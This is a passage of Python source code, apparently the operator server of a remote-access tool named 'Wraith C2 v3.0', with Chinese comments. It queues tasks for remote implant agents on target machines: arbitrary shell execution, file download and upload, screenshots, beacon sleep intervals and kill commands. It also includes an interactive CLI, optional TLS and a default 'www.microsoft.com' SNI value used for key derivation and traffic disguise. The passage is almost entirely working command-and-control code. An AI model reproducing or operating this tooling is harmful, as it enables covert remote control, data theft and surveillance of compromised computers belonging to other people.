            return False, "sleep must be 30-86400s"
        agents.add_task(agent_id, MSG_SLEEP, {"sec": str(sec)})
        a.lp_interval = sec
        return True, f"Sleep set to {sec}s"
    if task_type == "download":
        rpath = str(body.get("path", ""))
        if not rpath:
            return False, "path required"
        agents.add_task(agent_id, MSG_FILE_DL, {"path": rpath},
                        result_kind="download", result_path=rpath)
        return True, f"Queued DOWNLOAD: {rpath}"
    if task_type == "upload":
        rpath = str(body.get("path", ""))
        data_b64 = str(body.get("data", ""))
        if not rpath or not data_b64:
            return False, "path and base64 data required"
        try:
            base64.b64decode(data_b64, validate=True)
        except Exception:
            return False, "data must be valid base64"
        agents.add_task(agent_id, MSG_FILE_UL, {"path": rpath, "data": data_b64})
        return True, f"Queued UPLOAD: {rpath}"
    if task_type in ("screenshot", "screen"):
        agents.add_task(agent_id, MSG_SCREEN, {},
                        result_kind="screenshot", result_path="screenshot.png")
        return True, "Queued SCREENSHOT"
    if task_type in ("exit", "kill"):
        agents.add_task(agent_id, MSG_EXIT, {})
        return True, "Queued EXIT"
    return False, f"unknown task type: {task_type}"


def dispatch_command(agent_id, command):
    """解析 Web/CLI 输入的命令并下发"""
    parts = command.split(None, 1)
    cmd = parts[0].lower() if parts else ""
    arg = parts[1] if len(parts) > 1 else ""

    # list/ls 不需要 agent_id
    if cmd in ("list", "ls"):
        lines = []
        for aid, ag in agents.list_agents():
            s = "ONLINE" if ag.online else "OFFLINE"
            lines.append(f"  {aid[:12]}... {ag.hostname} ({ag.os_name}/{ag.arch}) {s}")
        return True, '\n'.join(lines) if lines else "No agents"

    a = agents.get(agent_id)
    if not a:
        return False, f"Agent {agent_id[:12]}... not found"

    if cmd == "help":
        return True, "cmd <shell> | sleep <sec> | download <path> | upload <path> <data> | screenshot | exit"

    elif cmd == "cmd" or cmd == "exec":
        if not arg: return False, "Usage: cmd <shell command>"
        agents.add_task(agent_id, MSG_EXEC, {"cmd": arg})
        return True, f"Queued EXEC: {arg[:60]}"

    elif cmd == "sleep":
        sec = int(arg) if arg.isdigit() else 60
        agents.add_task(agent_id, MSG_SLEEP, {"sec": str(sec)})
        a.lp_interval = sec
        return True, f"Sleep set to {sec}s"

    elif cmd == "download":
        if not arg: return False, "Usage: download <remote_path>"
        agents.add_task(agent_id, MSG_FILE_DL, {"path": arg}, result_kind="download", result_path=arg)
        return True, f"Queued DOWNLOAD: {arg}"

    elif cmd == "upload":
        p = arg.split(None, 1)
        if len(p) < 2: return False, "Usage: upload <remote_path> <data>"
        agents.add_task(agent_id, MSG_FILE_UL, {"path": p[0], "data": p[1]})
        return True, f"Queued UPLOAD: {p[0]}"

    elif cmd == "screenshot" or cmd == "screen":
        agents.add_task(agent_id, MSG_SCREEN, {}, result_kind="screenshot", result_path="screenshot.png")
        return True, "Queued SCREENSHOT"

    elif cmd == "exit" or cmd == "kill":
        agents.add_task(agent_id, MSG_EXIT, {})
        return True, "Queued EXIT"

    elif cmd == "results":
        results = a.results[-10:]
        if not results: return True, "No results yet"
        lines = []
        for r in results:
            lines.append(f"[{r['time']}] ({r['size']}B) {r['data'][:200]}")
        return True, '\n'.join(lines)

    else:
        # 默认当作 shell 命令执行
        agents.add_task(agent_id, MSG_EXEC, {"cmd": command})
        return True, f"Queued EXEC: {command[:60]}"

# =============================================================================
# 后台清理线程
# =============================================================================

def cleanup_loop():
    while True:
        time.sleep(30)
        agents.offline_check(timeout=180)

# =============================================================================
# 主入口
# =============================================================================

def main():
    import argparse
    parser = argparse.ArgumentParser(description="3c_server — Wraith C2 Server")
    parser.add_argument("--host", default="0.0.0.0", help="监听地址")
    parser.add_argument("--port", type=int, default=8080, help="HTTP 端口")
    parser.add_argument("--token", default=os.environ.get("C2_TOKEN", "default-token"),
                        help="认证令牌")
    parser.add_argument("--sni", default="www.microsoft.com",
                        help="SNI 域名 (密钥派生 salt, 须与客户端 SNI_HOST 一致)")
    parser.add_argument("--hostname", default="",
                        help="目标机 hostname (加入注册猜测列表, 局域网测试用)")
    parser.add_argument("--tls", action="store_true", help="启用 TLS (需 --cert --key)")
    parser.add_argument("--cert", default="cert.pem", help="TLS 证书路径")
    parser.add_argument("--key", default="key.pem", help="TLS 私钥路径")
    parser.add_argument("--no-web", action="store_true", help="禁用 Web GUI")
    args = parser.parse_args()

    server = ThreadingHTTPServer((args.host, args.port), C2Handler)
    server.daemon_threads = True  # keep-alive 线程不阻塞进程退出
    server.token = args.token
    server.sni = args.sni
    server.expected_hostname = args.hostname
    server.tls_enabled = False

    # TLS 支持 (自签证书即可, 局域网测试)
    if args.tls:
        import ssl
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(args.cert, args.key)
        server.socket = ctx.wrap_socket(server.socket, server_side=True)
        server.tls_enabled = True

    # 后台清理
    threading.Thread(target=cleanup_loop, daemon=True).start()

    scheme = "https" if args.tls else "http"
    # 本机访问地址 (0.0.0.0 无法被浏览器直接访问, 显示 127.0.0.1)
    gui_host = "127.0.0.1" if args.host in ("0.0.0.0", "::") else args.host
    print(f"""
╔══════════════════════════════════════════════════════╗
║         3c_server — Wraith C2 v3.0                  ║
╠══════════════════════════════════════════════════════╣
║  Listening: {args.host}:{args.port}                              ║
║  Path:  /api/v1/stream  (C2 endpoint)               ║
║  Token: {args.token[:16]}...                        ║
╠══════════════════════════════════════════════════════╣
║  Web GUI: {scheme}://{gui_host}:{args.port}            ║
║  CLI:     Type commands below                       ║
║  Type 'help' for available commands                 ║
╚══════════════════════════════════════════════════════╝
""")

    # CLI 线程
    def cli():
        global _cli_active
        _cli_active = True
        while True:
            try:
                line = input("C2> ").strip()
                if not line: continue
                if line == "help":
                    print("  list                         — List all agents")
                    print("  use <agent_id_prefix>        — Select agent")
                    print("  cmd <shell command>          — Execute command")
                    print("  sleep <seconds>              — Set beacon interval")
                    print("  download <remote_path>       — Download file")
                    print("  upload <remote_path> <data>  — Upload file")
                    print("  screenshot                   — Capture screen")
                    print("  results                      — Show recent results")
                    print("  exit                         — Kill agent")
                elif line.startswith("use "):
                    prefix = line[4:].strip()
                    found = None
                    for aid in agents.agents:
                        if aid.startswith(prefix):
                            found = aid; break
                    if found:
                        cli._selected = found
                        a = agents.get(found)
                        print(f"  Selected: {a.hostname} ({a.os_name}/{a.arch})")
                    else:
                        print(f"  Agent '{prefix}' not found")
                elif line == "list":
                    ok, msg = dispatch_command("", "list")
                    print(msg)
                else:
                    # 需要先选择 agent
                    selected = getattr(cli, '_selected', None)
                    if not selected:
                        print("  Use 'use <agent_id>' first")
                        continue
                    ok, msg = dispatch_command(selected, line)
                    print(f"  {'[OK]' if ok else '[ERR]'} {msg}")
            except (EOFError, KeyboardInterrupt):
                print("\nShutting down...")
                break

    import builtins
    if not args.no_web:
        threading.Thread(target=cli, daemon=True).start()

    try:
        print(f"[*] Listening on {args.host}:{args.port} ...")
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Server stopped.")
        server.shutdown()

if __name__ == "__main__":
    main()
